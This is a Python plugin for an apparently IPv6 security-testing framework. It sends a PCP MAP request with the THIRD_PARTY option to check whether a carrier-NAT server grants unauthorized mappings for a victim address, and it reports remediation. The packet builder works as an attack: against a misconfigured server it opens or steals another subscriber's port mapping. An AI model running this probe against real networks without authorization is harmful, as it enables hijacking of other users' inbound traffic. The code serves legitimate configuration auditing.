"""PCP THIRD_PARTY mapping probe (RFC 6887 Sec 13.1) - active-recon + impact.

Root cause: the PCP THIRD_PARTY option (RFC 6887 Sec 13.1, option code 1) lets a PCP client
request a mapping at the PCP server on behalf of a *different* internal host. RFC 6887 is
explicit that this is dangerous: the option "MUST NOT be implemented or used unless the
network ... is fully trusted"; customer premises equipment should "prohibit third-party
mappings by default"; and a server that prohibits it, or sees it from an unauthorized host,
"MUST generate an UNSUPP_OPTION response". So a service-provider PCP server (CGN / DS-Lite
AFTR, RFC 7291) that answers a THIRD_PARTY MAP from an unauthorized client with SUCCESS is
misconfigured: an attacker can open or steal the inbound port mapping of a victim's internal
address at the carrier NAT.

Active-recon: we send ONE PCP MAP request carrying a THIRD_PARTY option naming the victim's
internal address, then read the server's response code (UDP 5351). SUCCESS = the server
accepted an unauthorized third-party mapping (high); UNSUPP_OPTION / NOT_AUTHORIZED = the
server correctly refused (informational - the desired result). Nothing is sent in dry-run.
If the probe draws no reply we emit an explicit informational "no response" finding (inferred):
silence may mean the server is absent, UDP 5351 is filtered, or the request was silently
dropped - it is not proof the mapping was refused.
"""
from __future__ import annotations

import ipaddress
import os
import struct

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6
from scapy.packet import Raw

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, AttackResult, PluginOption

PCP_PORT = 5351                  # PCP server listening port (RFC 6887 Sec 19.1)
PCP_CLIENT_PORT = 0xA351         # fixed client source port so the sniff filter can match
PCP_VERSION = 2                  # RFC 6887 protocol version
R_REQUEST = 0                    # R bit: 0 = request
OPCODE_MAP = 1                   # MAP opcode (RFC 6887 Sec 11)
OPT_THIRD_PARTY = 1              # THIRD_PARTY option code (RFC 6887 Sec 13.1)

# PCP result codes (RFC 6887 Sec 7.4)
RESULT_NAMES = {
    0: "SUCCESS", 1: "UNSUPP_VERSION", 2: "NOT_AUTHORIZED", 3: "MALFORMED_REQUEST",
    4: "UNSUPP_OPCODE", 5: "UNSUPP_OPTION", 6: "MALFORMED_OPTION", 7: "NETWORK_FAILURE",
    8: "NO_RESOURCES", 9: "UNSUPP_PROTOCOL", 10: "USER_EX_QUOTA",
    11: "CANNOT_PROVIDE_EXTERNAL", 12: "ADDRESS_MISMATCH", 13: "EXCESSIVE_REMOTE_PEERS",
}
# Result codes that mean the server correctly rejected the third-party request.
REFUSED_OK = {2, 5}             # NOT_AUTHORIZED, UNSUPP_OPTION


def _addr16(ip: str) -> bytes:
    """128-bit on-wire form of an address; IPv4 as IPv4-mapped IPv6 (RFC 6887 Sec 5)."""
    addr = ipaddress.ip_address(ip)
    if addr.version == 4:
        return b"\x00" * 10 + b"\xff\xff" + addr.packed
    return addr.packed


def build_map_third_party(client_ip: str, victim_ip: str, *, lifetime: int,
                          protocol: int, internal_port: int,
                          nonce: bytes | None = None) -> bytes:
    """Serialise a PCP MAP request with a THIRD_PARTY option (RFC 6887 Figs 2, 9, 13).

    80 octets: 24 (common header) + 36 (MAP opcode data) + 20 (THIRD_PARTY option).
    """
    nonce = nonce or os.urandom(12)
    # Common request header (24 octets): Version=2, R|Opcode, Reserved, Lifetime, Client IP.
    r_opcode = (R_REQUEST << 7) | OPCODE_MAP
    header = struct.pack("!BBHI", PCP_VERSION, r_opcode, 0, lifetime) + _addr16(client_ip)
    # MAP opcode-specific data (36 octets): Nonce, Protocol, Reserved, ports, suggested ext IP.
    mapdata = (nonce
               + struct.pack("!B3xHH", protocol & 0xFF, internal_port & 0xFFFF, 0)
               + _addr16("::"))                         # suggested external IP = all-zeros
    # THIRD_PARTY option (20 octets): Code=1, Reserved, Length=16, Internal IP (the victim).
    option = struct.pack("!BBH", OPT_THIRD_PARTY, 0, 16) + _addr16(victim_ip)
    return header + mapdata + option


def parse_pcp_response(data: bytes) -> dict | None:
    """Pull (is_response, opcode, result) from a PCP message (RFC 6887 Fig 3). None if short."""
    if len(data) < 4 or data[0] != PCP_VERSION:
        return None
    r_opcode = data[1]
    return {
        "is_response": bool(r_opcode & 0x80),
        "opcode": r_opcode & 0x7F,
        "result": data[3],
    }


class PCPThirdPartyProbe(AttackPlugin):
    id = "pcp-third-party-probe"
    name = "PCP THIRD_PARTY mapping probe (carrier-NAT hijack)"
    category = "pcp"
    aliases = ("pcp-third-party", "third-party-map", "pcp-thirdparty-spoof")
    description = (
        "Send a PCP MAP with a THIRD_PARTY option (RFC 6887 opt 1) naming a victim's internal "
        "address; a SUCCESS response means the PCP/CGN server accepted an unauthorized "
        "third-party mapping (it can open/steal the victim's carrier-NAT port)."
    )
    survey_ref = "PCP"
    rfc_refs = ("RFC 6887", "RFC 6887 Sec 13.1", "RFC 6887 Sec 7.4", "RFC 6887 Sec 15",
                "RFC 7291")
    severity = "high"
    active = True
    dangerous = True
    requires_root = True
    efficacy = (
        "Only effective where a PCP server honours THIRD_PARTY from an unauthorized client - "
        "RFC 6887 requires it to be disabled by default on CPE and permitted only for "
        "authorized hosts on SP NAT, so a SUCCESS is a server misconfiguration; a compliant "
        "server answers UNSUPP_OPTION/NOT_AUTHORIZED. Also a configuration check."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("server", "PCP server (CGN / DS-Lite AFTR) IPv6 address",
                         default="2001:db8:a::1"),
            PluginOption("victim", "victim's internal IP the mapping is requested for "
                                   "(THIRD_PARTY option; must differ from our source)",
                         default="2001:db8:a::2"),
            PluginOption("protocol", "upper-layer protocol for the mapping (6=TCP, 17=UDP, "
                                     "0=all)", default=6, type=int),
            PluginOption("internal-port", "internal port to map (0 = all ports)",
                         default=0, type=int),
            PluginOption("lifetime", "requested mapping lifetime in seconds",
                         default=3600, type=int),
            PluginOption("server-mac", "explicit PCP server MAC (skips ND resolution)",
                         default=None),
            PluginOption("cleanup", "after a SUCCESS, send a lifetime-0 PCP request to delete "
                                    "the mapping we created (RFC 6887 Sec 15) so the probe "
                                    "leaves no state behind (default off, single-shot)",
                         is_flag=True, default=False),
        ]

    def build(self, ctx: AttackContext) -> list:
        server = str(ctx.opt("server", "2001:db8:a::1"))
        victim = str(ctx.opt("victim", "2001:db8:a::2"))
        client_ip = str(ctx.src_ip or "::")
        pcp = build_map_third_party(
            client_ip, victim,
            lifetime=int(ctx.opt("lifetime", 3600)),
            protocol=int(ctx.opt("protocol", 6)),
            internal_port=int(ctx.opt("internal-port", 0)),
        )
        mac = wire.peer_mac(server, ctx.interface, sending=ctx.mode.sends_packets,
                            explicit=ctx.opt("server-mac"))
        eth = wire.ether_for(server, str(ctx.src_mac), dst_mac=mac)
        return [eth / IPv6(src=client_ip, dst=server)
                / UDP(sport=PCP_CLIENT_PORT, dport=PCP_PORT) / Raw(load=pcp)]

    def sniff_filter(self, ctx: AttackContext) -> str:
        # PCP responses come from the server's port 5351 (RFC 6887 Sec 8.1).
        return f"udp and src port {PCP_PORT}"

    def analyze(self, ctx: AttackContext, packets: list) -> list[dict]:
        server_opt = str(ctx.opt("server", "?"))
        victim = str(ctx.opt("victim", "?"))
        seen: dict[tuple[str, int], dict] = {}
        for pkt in packets:
            try:
                if not (pkt.haslayer(UDP) and int(pkt[UDP].sport) == PCP_PORT):
                    continue
                parsed = parse_pcp_response(bytes(pkt[UDP].payload))
                if parsed is None or not parsed["is_response"]:
                    continue
                if parsed["opcode"] != OPCODE_MAP:
                    continue
                src = pkt[IPv6].src if pkt.haslayer(IPv6) else server_opt
                code = parsed["result"]
                key = (src, code)
                if key in seen:
                    continue
                seen[key] = self._finding(src, victim, code)
            except Exception:
                continue
        findings = list(seen.values())
        if not findings and ctx.mode.sends_packets:
            # We actually sent a THIRD_PARTY probe but no valid PCP MAP response came back.
            findings.append(self._no_response(server_opt, victim))
        return findings

    def _finding(self, server: str, victim: str, code: int) -> dict:
        name = RESULT_NAMES.get(code, f"code {code}")
        if code == 0:
            return {
                "type": "pcp-third-party-accepted",
                "title": "PCP server accepted an unauthorized THIRD_PARTY mapping",
                "severity": "high", "vantage": "observable",
                "rfc": "RFC 6887 Sec 13.1; RFC 6887 Sec 7.4",
                "detail": (
                    f"PCP server {server} returned SUCCESS to a THIRD_PARTY MAP for victim "
                    f"{victim} sent by an unauthorized client - it will open/steal the "
                    "victim's carrier-NAT (CGN) port mapping. RFC 6887 requires THIRD_PARTY to "
                    "be prohibited by default and permitted only for authorized hosts."
                ),
                "evidence": f"PCP MAP response result=0 (SUCCESS) from {server}",
                "remediation": self.remediation(),
            }
        if code in REFUSED_OK:
            return {
                "type": "pcp-third-party-refused",
                "title": f"PCP server refused the THIRD_PARTY request ({name}) - correctly configured",
                "severity": "info", "vantage": "observable",
                "rfc": "RFC 6887 Sec 13.1; RFC 6887 Sec 7.4",
                "detail": (
                    f"PCP server {server} rejected the THIRD_PARTY MAP for {victim} with "
                    f"{name} - the RFC 6887-compliant response to an unauthorized third-party "
                    "request. No third-party mapping was created."
                ),
                "evidence": f"PCP MAP response result={code} ({name}) from {server}",
                "remediation": self.remediation(),
            }
        return {
            "type": "pcp-third-party-other",
            "title": f"PCP server returned {name} to the THIRD_PARTY request",
            "severity": "low", "vantage": "observable",
            "rfc": "RFC 6887 Sec 7.4",
            "detail": (
                f"PCP server {server} answered the THIRD_PARTY MAP for {victim} with {name} "
                f"(result {code}); it did not grant the mapping, but did not cleanly refuse "
                "with NOT_AUTHORIZED/UNSUPP_OPTION either."
            ),
            "evidence": f"PCP MAP response result={code} ({name}) from {server}",
            "remediation": self.remediation(),
        }

    def _no_response(self, server: str, victim: str) -> dict:
        return {
            "type": "pcp-no-response",
            "title": "No PCP response to the THIRD_PARTY probe",
            "severity": "info", "vantage": "inferred",
            "rfc": "RFC 6887 Sec 8.1; RFC 6887 Sec 13.1",
            "detail": (
                f"Sent a THIRD_PARTY MAP for {victim} to PCP server {server}:{PCP_PORT} but saw "
                "no valid PCP MAP response within the listen window. The server may be absent, "
                "UDP 5351 may be filtered on the path, or the server silently dropped the "
                "request (RFC 6887 does not require a response to an unprocessable message). "
                "Silence is NOT proof the mapping was refused - re-probe, lengthen --timeout, "
                "or verify out of band before concluding."
            ),
            "evidence": f"no valid PCP MAP response from {server}:{PCP_PORT} within the window",
            "remediation": self.remediation(),
        }

    def cleanup(self, ctx: AttackContext, result: AttackResult) -> list:
        """RFC 6887 Sec 15: if --cleanup is set and the probe got SUCCESS, delete the
        mapping we created by re-sending the same MAP + THIRD_PARTY with Lifetime 0, so an
        authorized probe does not leave a live third-party mapping on the carrier NAT."""
        if not ctx.opt("cleanup"):
            return []
        if not any(f.get("type") == "pcp-third-party-accepted" for f in result.findings):
            return []
        server = str(ctx.opt("server", "2001:db8:a::1"))
        victim = str(ctx.opt("victim", "2001:db8:a::2"))
        client_ip = str(ctx.src_ip or "::")
        pcp = build_map_third_party(
            client_ip, victim, lifetime=0,          # Lifetime 0 == delete the mapping
            protocol=int(ctx.opt("protocol", 6)),
            internal_port=int(ctx.opt("internal-port", 0)),
        )
        mac = wire.peer_mac(server, ctx.interface, sending=ctx.mode.sends_packets,
                            explicit=ctx.opt("server-mac"))
        eth = wire.ether_for(server, str(ctx.src_mac), dst_mac=mac)
        return [eth / IPv6(src=client_ip, dst=server)
                / UDP(sport=PCP_CLIENT_PORT, dport=PCP_PORT) / Raw(load=pcp)]

    def remediation(self) -> str:
        return (
            "On the PCP/CGN server, prohibit the THIRD_PARTY option by default (RFC 6887 "
            "Sec 13.1) and permit it only for explicitly authorized management hosts, over a "
            "trusted path; a server seeing it from an unauthorized client MUST answer "
            "UNSUPP_OPTION. Rate-limit and authenticate PCP (PCP authentication, RFC 7652), "
            "and filter UDP 5351 at the subscriber edge."
        )
